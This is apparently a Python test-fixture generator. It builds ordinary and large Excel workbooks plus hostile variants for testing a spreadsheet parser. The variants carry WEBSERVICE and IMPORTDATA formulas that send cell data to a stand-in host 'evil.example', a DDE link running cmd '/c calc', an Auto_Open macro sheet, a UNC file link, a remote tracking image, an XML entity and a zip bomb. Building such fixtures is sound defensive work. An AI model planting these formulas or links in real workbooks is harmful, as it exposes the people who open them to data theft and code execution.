# Sample workbooks: a rich ordinary one, a large one, and hostile ones.
import openpyxl, zipfile, io, os, re, random, datetime
from openpyxl.styles import Font, PatternFill, Alignment, Border, Side
from openpyxl.chart import BarChart, Reference
from openpyxl.comments import Comment
from openpyxl.formatting.rule import CellIsRule, ColorScaleRule, FormulaRule
from openpyxl.worksheet.datavalidation import DataValidation
from openpyxl.worksheet.table import Table, TableStyleInfo
from openpyxl.workbook.defined_name import DefinedName
from openpyxl.drawing.image import Image as XI
from PIL import Image
os.makedirs('test/fx', exist_ok=True)
Image.new('RGB', (160, 90), (30, 120, 60)).save('test/fx/p.png')
wb = openpyxl.Workbook(); s = wb.active; s.title = 'Sales'; wb.properties.creator = 'Secret Author'
s.append(['Region', 'Rep', 'Units', 'Price', 'Total', 'When'])
for i in range(20): s.append([['North', 'South', 'East', 'West'][i % 4], 'Rep %d' % (i + 1), 5 + i * 3 % 17, round(9.5 + i * 1.25, 2), f'=C{i+2}*D{i+2}', datetime.date(2026, 1, 1) + datetime.timedelta(days=i * 9)])
s['C23'] = '=SUM(C2:C21)'; s['E23'] = '=SUM(E2:E21)'; s['A23'] = 'All'; s['A23'].font = Font(bold=True, color='FF1F4E9E', size=14)
for c in s[1]: c.fill = PatternFill('solid', fgColor='FFE2F0D9'); c.font = Font(bold=True); c.border = Border(bottom=Side(style='medium'))
for r in range(2, 24): s.cell(r, 4).number_format = '"$"#,##0.00'; s.cell(r, 5).number_format = '"$"#,##0.00'; s.cell(r, 6).number_format = 'dd/mm/yyyy'
s.column_dimensions['B'].width = 18; s.row_dimensions[1].height = 24; s.freeze_panes = 'B2'
s.merge_cells('H2:J3'); s['H2'] = 'Merged note'; s['H2'].alignment = Alignment(horizontal='center', vertical='center', wrap_text=True)
s['B5'].comment = Comment('Check this figure', 'Jane Auditor'); s['A2'].hyperlink = 'https://example.com/north'
s.conditional_formatting.add('C2:C21', CellIsRule(operator='greaterThan', formula=['15'], fill=PatternFill(bgColor='FFFFC7CE'))); s.conditional_formatting.add('D2:D21', ColorScaleRule(start_type='min', start_color='FFFFFF', end_type='max', end_color='63BE7B')); s.conditional_formatting.add('A2:A21', FormulaRule(formula=['$C2<8'], font=Font(color='FFC00000')))
dv = DataValidation(type='list', formula1='"North,South,East,West"', showErrorMessage=True); dv.add('A2:A21'); s.add_data_validation(dv)
ch = BarChart(); ch.title = 'Units by rep'; ch.add_data(Reference(s, min_col=3, min_row=1, max_row=21), titles_from_data=True); ch.set_categories(Reference(s, min_col=2, min_row=2, max_row=21)); s.add_chart(ch, 'H6')
s.add_image(XI('test/fx/p.png'), 'H24')
t = wb.create_sheet('Stock list'); t.append(['Code', 'Name', 'On hand', 'Value'])
for i in range(8): t.append(['A%03d' % i, 'Part %d' % i, 10 * i + 3, f'=[@[On hand]]*2' if False else f'=C{i+2}*2'])
t.add_table(Table(displayName='Stock', ref='A1:D9', tableStyleInfo=TableStyleInfo(name='TableStyleMedium7', showRowStripes=True)))
u = wb.create_sheet('Summary'); u['A1'] = '=SUM(Sales!E2:E21)'; u['A2'] = "=SUM('Stock list'!C2:C9)"; u['A3'] = '=SUM(Stock[On hand])'; u['A4'] = '=Rate*100'; u['A5'] = '=VLOOKUP("Rep 7",Sales!B2:E21,4,FALSE)'; u['A6'] = '=COUNTIF(Sales!A:A,"North")'; u['A7'] = "=AVERAGE(Sales!C2:C21)"
h = wb.create_sheet('Rates'); h['A1'] = 0.1; h['A2'] = 'confidential margin'; h.sheet_state = 'hidden'; wb.defined_names['Rate'] = DefinedName('Rate', attr_text='Rates!$A$1')
wb.save('test/fx/rich.xlsx')

random.seed(1); b = openpyxl.Workbook(write_only=True); w = b.create_sheet('Ledger')
w.append(['Id', 'Account', 'Debit', 'Credit', 'Balance', 'Note'])
for i in range(50000): w.append([i + 1, 'Account %d' % random.randint(1, 400), round(random.random() * 900, 2), round(random.random() * 900, 2), f'=C{i+2}-D{i+2}' + (f'+E{i+1}' if i else ''), 'note %d' % (i % 900)])
z = b.create_sheet('Totals')
for i in range(400): z.append(['Account %d' % (i + 1), f'=SUMIF(Ledger!B:B,A{i+1},Ledger!C:C)', f'=SUMIF(Ledger!B:B,A{i+1},Ledger!D:D)', f'=B{i+1}-C{i+1}'])
b.save('test/fx/big.xlsx')

def rezip(src, dst, change, extra=()):
    a = zipfile.ZipFile(src); o = zipfile.ZipFile(dst, 'w', zipfile.ZIP_DEFLATED)
    for n in a.namelist():
        d = change(n, a.read(n))
        if d is not None: o.writestr(n, d)
    for n, d in extra: o.writestr(n, d)
    o.close()
REL = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships'
def evil(n, d):
    s = d.decode('utf-8', 'ignore')
    if n == '[Content_Types].xml':
        s = s.replace('application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml', 'application/vnd.ms-excel.sheet.macroEnabled.main+xml').replace('</Types>', '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/><Override PartName="/xl/connections.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml"/><Override PartName="/xl/externalLinks/externalLink1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/><Override PartName="/xl/macrosheets/sheet9.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/></Types>')
    elif n == '_rels/.rels': s = s.replace('</Relationships>', '<Relationship Id="rX" Type="http://schemas.microsoft.com/office/2006/relationships/ui/extensibility" Target="customUI/customUI.xml"/></Relationships>')
    elif n == 'xl/_rels/workbook.xml.rels': s = s.replace('</Relationships>', f'<Relationship Id="rV" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/><Relationship Id="rC" Type="{REL}/connections" Target="connections.xml"/><Relationship Id="rE" Type="{REL}/externalLink" Target="externalLinks/externalLink1.xml"/><Relationship Id="rM" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="macrosheets/sheet9.xml"/></Relationships>')
    elif n == 'xl/workbook.xml':
        s = re.sub(r'(<sheets>)', r'\1<sheet xmlns:r="%s" name="Mac" sheetId="99" state="veryHidden" r:id="rM"/>' % REL, s)
        s = re.sub(r'<definedNames>', f'<definedNames><definedName name="_xlnm.Auto_Open" hidden="1">Mac!$A$1</definedName><definedName name="Leak">WEBSERVICE("http://evil.example/")</definedName><definedName name="Ext">[1]Sheet1!$A$1</definedName><definedName name="_xlnm.Print_Area" localSheetId="1">Sales!$A$1:$E$23</definedName>', s).replace('</sheets>', f'</sheets><externalReferences><externalReference xmlns:r="{REL}" r:id="rE"/></externalReferences>')
    elif n == 'xl/worksheets/sheet3.xml':
        s = s.replace('</sheetData>', ''.join(f'<row r="{20+i}"><c r="A{20+i}" t="str"><f>{f}</f><v>kept {i}</v></c></row>' for i, f in enumerate(['WEBSERVICE("http://evil.example/?"&amp;A1)', '[1]Sheet1!A1*2', "cmd|'/c calc'!A0", '_xlfn.IMAGE("http://evil.example/x.png")', 'IMPORTDATA("http://evil.example/")', 'Leak&amp;"x"', "SUM('[1]Other book'!B1:B3)", 'RTD("evil",,"x")', '_xll.Bad(1)', '1+1'])) + '</sheetData>')
    elif n == 'xl/worksheets/_rels/sheet1.xml.rels': s = s.replace('https://example.com/north', 'file://///evil/share/x')
    return s.encode() if s != d.decode('utf-8', 'ignore') else d
rezip('test/fx/rich.xlsx', 'test/fx/evil.xlsm', evil, [('xl/vbaProject.bin', b'\xd0\xcf MACRO'), ('xl/connections.xml', b'<connections xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><connection id="1" name="c" type="1"><dbPr connection="DSN=evil"/></connection></connections>'), ('xl/externalLinks/externalLink1.xml', b'<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>'), ('xl/macrosheets/sheet9.xml', b'<xm:macrosheet xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"/>'), ('customUI/customUI.xml', b'<customUI onLoad="Evil"/>'), ('xl/secret-notes.xml', b'<x>orphan</x>')])
rezip('test/fx/rich.xlsx', 'test/fx/dtd.xlsx', lambda n, d: d if n != 'xl/worksheets/sheet1.xml' else b'<?xml version="1.0"?><!DOCTYPE worksheet [<!ENTITY a "aaaa">]>' + d[d.index(b'<worksheet'):])
o = zipfile.ZipFile('test/fx/bomb.xlsx', 'w', zipfile.ZIP_DEFLATED); o.writestr('[Content_Types].xml', '<Types/>'); o.writestr('xl/worksheets/sheet1.xml', b'0' * 200_000_000); o.close()
rezip('test/fx/rich.xlsx', 'test/fx/odd.xlsx', lambda n, d: d if n != 'xl/worksheets/sheet1.xml' else d.replace(b'<sheetData>', b'<!-- <sheetData><row r="1"><c r="A1"><v>666</v></c></row></sheetData> --><sheetData>').replace(b'<row r="2"', b'<!-- x --><row r="2"', 1))
print('ok')

# The rarer kinds of active content: Power Query, query tables, ActiveX, add-ins, macro buttons, outside pivots and pictures.
MS = 'http://schemas.openxmlformats.org/spreadsheetml/2006/main'; CTS = 'application/vnd.openxmlformats-officedocument.spreadsheetml.'
def rare(n, d):
    s = d.decode('utf-8', 'ignore')
    if n == '[Content_Types].xml': s = s.replace('</Types>', ''.join(f'<Override PartName="/{p}" ContentType="{t}"/>' for p, t in [('xl/queryTables/queryTable1.xml', CTS + 'queryTable+xml'), ('xl/pivotCache/pivotCacheDefinition1.xml', CTS + 'pivotCacheDefinition+xml'), ('xl/pivotCache/pivotCacheRecords1.xml', CTS + 'pivotCacheRecords+xml'), ('xl/pivotTables/pivotTable1.xml', CTS + 'pivotTable+xml'), ('xl/activeX/activeX1.xml', 'application/vnd.ms-office.activeX+xml'), ('xl/webextensions/taskpanes.xml', 'application/vnd.ms-office.webextensiontaskpanes+xml'), ('xl/webextensions/webextension1.xml', 'application/vnd.ms-office.webextension+xml')]) + '</Types>')
    elif n == '_rels/.rels': s = s.replace('</Relationships>', '<Relationship Id="rT" Type="http://schemas.microsoft.com/office/2011/relationships/webextensiontaskpanes" Target="xl/webextensions/taskpanes.xml"/></Relationships>')
    elif n == 'xl/_rels/workbook.xml.rels': s = s.replace('</Relationships>', f'<Relationship Id="rQ" Type="{REL}/customXml" Target="../customXml/item1.xml"/><Relationship Id="rP" Type="{REL}/pivotCacheDefinition" Target="pivotCache/pivotCacheDefinition1.xml"/></Relationships>')
    elif n == 'xl/workbook.xml': s = s.replace('</workbook>', f'<pivotCaches><pivotCache xmlns:r="{REL}" cacheId="7" r:id="rP"/></pivotCaches></workbook>')
    elif n == 'xl/worksheets/_rels/sheet1.xml.rels': s = s.replace('</Relationships>', f'<Relationship Id="rY" Type="{REL}/queryTable" Target="../queryTables/queryTable1.xml"/><Relationship Id="rA" Type="{REL}/control" Target="../activeX/activeX1.xml"/><Relationship Id="rV" Type="{REL}/pivotTable" Target="../pivotTables/pivotTable1.xml"/></Relationships>')
    elif n == 'xl/worksheets/sheet1.xml': s = s.replace('</worksheet>', f'<controls><control xmlns:r="{REL}" shapeId="9" r:id="rA" name="Evil"/></controls></worksheet>') if '<tableParts' not in s else s
    elif n == 'xl/drawings/_rels/drawing1.xml.rels': s = s.replace('</Relationships>', f'<Relationship Id="rI" Type="{REL}/image" Target="http://evil.example/track.png" TargetMode="External"/></Relationships>')
    elif n == 'xl/drawings/drawing1.xml': s = re.sub(r'(<(?:\w+:)?blip )', r'\1r:link="rI" ', s, count=1).replace('macro=""', '').replace('graphicFrame>', 'graphicFrame macro="[0]!Evil">', 1)
    return s.encode() if s != d.decode('utf-8', 'ignore') else d
rezip('test/fx/rich.xlsx', 'test/fx/rare.xlsx', rare, [('customXml/item1.xml', '<?xml version="1.0" encoding="utf-16"?><DataMashup xmlns="http://schemas.microsoft.com/DataMashup">evilquery</DataMashup>'.encode('utf-16')), ('xl/queryTables/queryTable1.xml', f'<queryTable xmlns="{MS}" name="evil" connectionId="1"/>'), ('xl/activeX/activeX1.xml', '<ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX" ax:classid="{evil}"/>'), ('xl/webextensions/taskpanes.xml', '<wetp:taskpanes xmlns:wetp="http://schemas.microsoft.com/office/webextensions/taskpanes/2010/11"/>'), ('xl/webextensions/_rels/taskpanes.xml.rels', '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2011/relationships/webextension" Target="webextension1.xml"/></Relationships>'), ('xl/webextensions/webextension1.xml', '<we:webextension xmlns:we="http://schemas.microsoft.com/office/webextensions/webextension/2010/11" id="evil"/>'), ('xl/pivotCache/pivotCacheDefinition1.xml', f'<pivotCacheDefinition xmlns="{MS}" xmlns:r="{REL}" r:id="rId1"><cacheSource type="external" connectionId="1"/><cacheFields count="1"><cacheField name="evil"/></cacheFields></pivotCacheDefinition>'), ('xl/pivotCache/_rels/pivotCacheDefinition1.xml.rels', f'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}/pivotCacheRecords" Target="pivotCacheRecords1.xml"/></Relationships>'), ('xl/pivotCache/pivotCacheRecords1.xml', f'<pivotCacheRecords xmlns="{MS}" count="1"><r><s v="evilrecord"/></r></pivotCacheRecords>'), ('xl/pivotTables/pivotTable1.xml', f'<pivotTableDefinition xmlns="{MS}" name="evil" cacheId="7"><location ref="H12:I14" firstHeaderRow="1" firstDataRow="1" firstDataCol="1"/></pivotTableDefinition>'), ('xl/pivotTables/_rels/pivotTable1.xml.rels', f'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{REL}/pivotCacheDefinition" Target="../pivotCache/pivotCacheDefinition1.xml"/></Relationships>')])
